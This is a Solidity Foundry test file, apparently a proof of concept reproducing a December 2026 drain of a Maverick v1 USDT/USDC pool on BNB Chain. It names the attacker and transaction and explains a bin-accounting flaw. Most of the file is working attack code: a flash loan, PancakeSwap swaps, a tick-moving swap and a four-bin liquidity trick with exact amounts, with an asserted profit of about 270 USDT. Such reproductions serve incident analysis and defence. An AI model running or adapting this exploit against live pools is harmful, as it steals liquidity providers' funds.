// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// MaverickBinPool02 bin-accounting drain PoC (BNB Chain, 2026-12-04). Offline suite.
//
// Reproduces attack tx 1 (the Maverick v1 USDT/USDC pool) end to end on a localhost anvil fork
// warmed from the archive. Every protocol call is a typed call on the real BSC contracts in the
// snapshot: the Lista Moolah flash loan, the PancakeRouter V2 swaps, the Maverick v1 Position NFT
// and the USDT/USDC pool. The only cheats are deal()/vm.label in the negative control; the exploit
// path uses no deal and funds itself entirely from the flash loan.
//
// @KeyInfo - Total Lost : 267.63 USDT (the USDT/USDC pool lost 267.63 USDT and all 7.29 USDC of its
//   reserves; it was left with 7.30 of its 274.93 USDT). The attacker netted 270.815561696918627881
//   USDT on this transaction (it differs from the pool loss because the USDC leg is routed through
//   PancakeSwap).
// Attacker : https://bscscan.com/address/0x2323cd8e8fd329374e79299d69fe76fc62ccff9d
// Attack Contract : https://bscscan.com/address/0x674e40ad82a0829a09964ae5e11d49e4cf5d4c6b (created in the attack tx)
// Vulnerable Contract : Maverick v1 USDT/USDC pool https://bscscan.com/address/0xf7cfca5380452540ee6cbbba4fb6267073ae2f0a (unverified)
// Attack Tx : https://bscscan.com/tx/0xa5700ca8d4e6d01a3f4af083fdee0cf1f03cf1ba2bbf2235a917508fcace5485 (block 137300602, 2026-12-04 02:24:47 UTC)
//
// @Analysis
// The flaw is the one of the first MaverickBinPool incident (20 minutes earlier, another sender). At one
// tick the attack deposits four bins (kinds 0-3) with X of tokenA each. The kind-0 bin gets 1 wei of
// tokenB; the other three are sized 1000 wei of tokenA smaller, which leaves them with 0 tokenB. A
// tokenB-in swap for 2X of tokenA then pays out 2X but debits only the kind-0 bin: the three 0-tokenB
// bins keep their full tokenA. Removing the four bins returns 3X of tokenA plus the tokenB paid, so the
// attack gets X of tokenA more than it put in. X is what the other LPs' bins hold; those bins still
// record it but the pool no longer has it.
//
// Unlike the first pool, this pool was in ordinary use: the active tick (14) held other LPs' liquidity
// and their tokenB sat in the ticks just above. The attack therefore starts with an ordinary swap: it
// adds a tokenB-only bin at a tick above every LP bin (18), buys the pool's whole tokenB balance with
// tokenA at the pool's price (7.30 USDT for 7.29 USDC), which moves the active tick up to its own bin,
// and removes that bin. After this every other LP bin holds tokenA only, below the active tick, and the
// four-bin step runs at the attacker's tick exactly as in the first incident.
//
// A flash loan of 2,199.44 USDT from Lista Moolah supplies the working capital: part swapped to USDC on
// PancakeSwap V2 (824.79 USDT -> 818.30 USDC), the ordinary swap and the four-bin step with X =
// 274.929608129163978613 USDT, all the USDC sold back to USDT, and the loan repaid. The profit matches
// the receipt to the wei. The test contract address already holds 26.54 USDT at block 137,300,601, so
// the USDT profit is measured as the balance change (the pre-existing dust cancels and is not spent).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMaverickPool {
    struct AddLiquidityParams {
        uint8 kind;
        int32 pos;
        bool isDelta;
        uint128 deltaA;
        uint128 deltaB;
    }

    struct RemoveLiquidityParams {
        uint128 binId;
        uint128 amount;
    }

    function addLiquidity(uint256 tokenId, AddLiquidityParams[] calldata params, bytes calldata data)
        external
        returns (uint256, uint256, bytes memory);
    function removeLiquidity(address recipient, uint256 tokenId, RemoveLiquidityParams[] calldata params)
        external
        returns (uint256, uint256, bytes memory);
    function swap(address recipient, uint256 amount, bool tokenAIn, bool exactOutput, uint256 sqrtPriceLimit, bytes calldata data)
        external
        returns (uint256, uint256);
    function binPositions(int32 tick, uint256 kind) external view returns (uint128);
}

interface IPosition {
    function mint(address to) external returns (uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

contract MaverickBinPool02_exp is Test {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955); // tokenA
    IERC20 constant USDC = IERC20(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d); // tokenB
    IPosition constant POSITION = IPosition(0x23Aeaf001E5DF9d7410EE6C6916f502b7aC8e9D0);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMaverickPool constant POOL = IMaverickPool(0xf7cfCA5380452540eE6CBbbA4FB6267073Ae2F0a); // USDT/USDC pool

    int32 constant TICK = 18; // the attacker's tick, above every other LP's bin
    uint256 constant LOAN = 2_199_436_865_033_311_828_904; // USDT flash loan from Moolah
    uint256 constant A_TO_B = 824_788_824_387_491_935_839; // USDT swapped to USDC on PancakeSwap
    uint128 constant POOL_B = 7_293_128_333_289_819_938; // the pool's USDC, bought in the ordinary swap
    uint128 constant X = 274_929_608_129_163_978_613; // the pool's USDT, deposited in each of the four bins

    bool payA; // which token the running pool swap pays in
    bool controlMode;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 137_300_601);
        vm.label(address(USDT), "USDT");
        vm.label(address(USDC), "USDC");
        vm.label(address(POSITION), "MaverickV1 Position");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeRouterV2");
        vm.label(address(POOL), "MaverickV1 USDT/USDC Pool");
    }

    function testExploit() public {
        uint256 poolA = USDT.balanceOf(address(POOL));
        uint256 poolB = USDC.balanceOf(address(POOL));
        uint256 before = USDT.balanceOf(address(this));

        MOOLAH.flashLoan(address(USDT), LOAN, "");

        uint256 profit = USDT.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("pool USDT lost", poolA - USDT.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("pool USDC lost", poolB - USDC.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("pool USDT left", USDT.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("attacker USDT profit", profit, 18);
        assertEq(profit, 270_815_561_696_918_627_881);
    }

    // Negative control: the SAME ordinary-swap entry (buy the pool's USDC via a tokenB bin above every
    // LP bin, moving the active tick), but WITHOUT the four-bin accounting exploit. A plain round trip
    // only pays PancakeSwap and pool fees, so it cannot profit. This isolates the four-bin step as the
    // sole source of the attacker's gain. Cheat-OK: the capital is dealt instead of flash-borrowed
    // because the benign path has nothing to repay with.
    function testControl_NoFourBinNoProfit() public {
        deal(address(USDT), address(this), LOAN);
        uint256 before = USDT.balanceOf(address(this));

        uint256 tokenId = POSITION.mint(address(this));
        // 0. Buy USDC on PancakeSwap.
        sell(USDT, USDC, A_TO_B);
        // 1. Ordinary swap: a USDC-only bin above every LP bin, buy the pool's USDC with USDT, remove the bin.
        add(tokenId, 0, 0, POOL_B);
        payA = true;
        POOL.swap(address(this), POOL_B, true, true, 0, "");
        remove(tokenId, 1);
        // No four-bin step, no 2X swap: sell all the USDC back to USDT on PancakeSwap.
        sell(USDC, USDT, USDC.balanceOf(address(this)));

        int256 net = int256(USDT.balanceOf(address(this))) - int256(before);
        emit log_named_decimal_int("control net USDT (no four-bin step)", net, 18);
        assertLt(net, 0);
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH));
        attack();
        USDT.approve(address(MOOLAH), assets);
    }

    function attack() internal {
        // 0. Buy USDC on PancakeSwap.
        sell(USDT, USDC, A_TO_B);
        uint256 tokenId = POSITION.mint(address(this));

        // 1. Ordinary swap: a USDC-only bin above every LP bin, buy the pool's USDC with USDT, remove the bin.
        // The active tick is now the attacker's and every other LP bin holds USDT only.
        add(tokenId, 0, 0, POOL_B);
        payA = true;
        POOL.swap(address(this), POOL_B, true, true, 0, "");
        remove(tokenId, 1);

        // 2. Four bins at that tick. Kind 0 takes X = the LPs' USDT and 1 wei of USDC. Kinds 1-3 are 1000 wei
        // smaller, which leaves them with no USDC.
        add(tokenId, 0, X, 1);
        for (uint8 k = 1; k < 4; k++) add(tokenId, k, X - 1000, 100);

        // 3. Buy 2X of USDT with USDC at the pool's own price (the USDC comes back with the kind-0 bin).
        payA = false;
        POOL.swap(address(this), 2 * uint256(X), false, true, 0, "");

        // 4. Withdraw the four bins and sell all the USDC back to USDT on PancakeSwap.
        remove(tokenId, 4);
        sell(USDC, USDT, USDC.balanceOf(address(this)));
    }

    function sell(IERC20 tokenIn, IERC20 tokenOut, uint256 amount) internal {
        tokenIn.approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(tokenIn), address(tokenOut));
        ROUTER.swapExactTokensForTokens(amount, 1, path, address(this), block.timestamp);
    }

    function add(uint256 tokenId, uint8 kind, uint128 a, uint128 b) internal {
        IMaverickPool.AddLiquidityParams[] memory p = new IMaverickPool.AddLiquidityParams[](1);
        p[0] = IMaverickPool.AddLiquidityParams(kind, TICK, false, a, b);
        POOL.addLiquidity(tokenId, p, "");
    }

    // Withdraws the bins of kinds 0..kinds-1 at the attacker's tick.
    function remove(uint256 tokenId, uint8 kinds) internal {
        IMaverickPool.RemoveLiquidityParams[] memory p = new IMaverickPool.RemoveLiquidityParams[](kinds);
        for (uint8 k = 0; k < kinds; k++) {
            p[k] = IMaverickPool.RemoveLiquidityParams(POOL.binPositions(TICK, k), type(uint128).max);
        }
        POOL.removeLiquidity(address(this), tokenId, p);
    }

    function addLiquidityCallback(uint256 amountA, uint256 amountB, bytes calldata) external {
        require(msg.sender == address(POOL));
        if (amountA > 0) USDT.transfer(msg.sender, amountA);
        if (amountB > 0) USDC.transfer(msg.sender, amountB);
    }

    function swapCallback(uint256 amountToPay, uint256, bytes calldata) external {
        require(msg.sender == address(POOL));
        (payA ? USDT : USDC).transfer(msg.sender, amountToPay);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
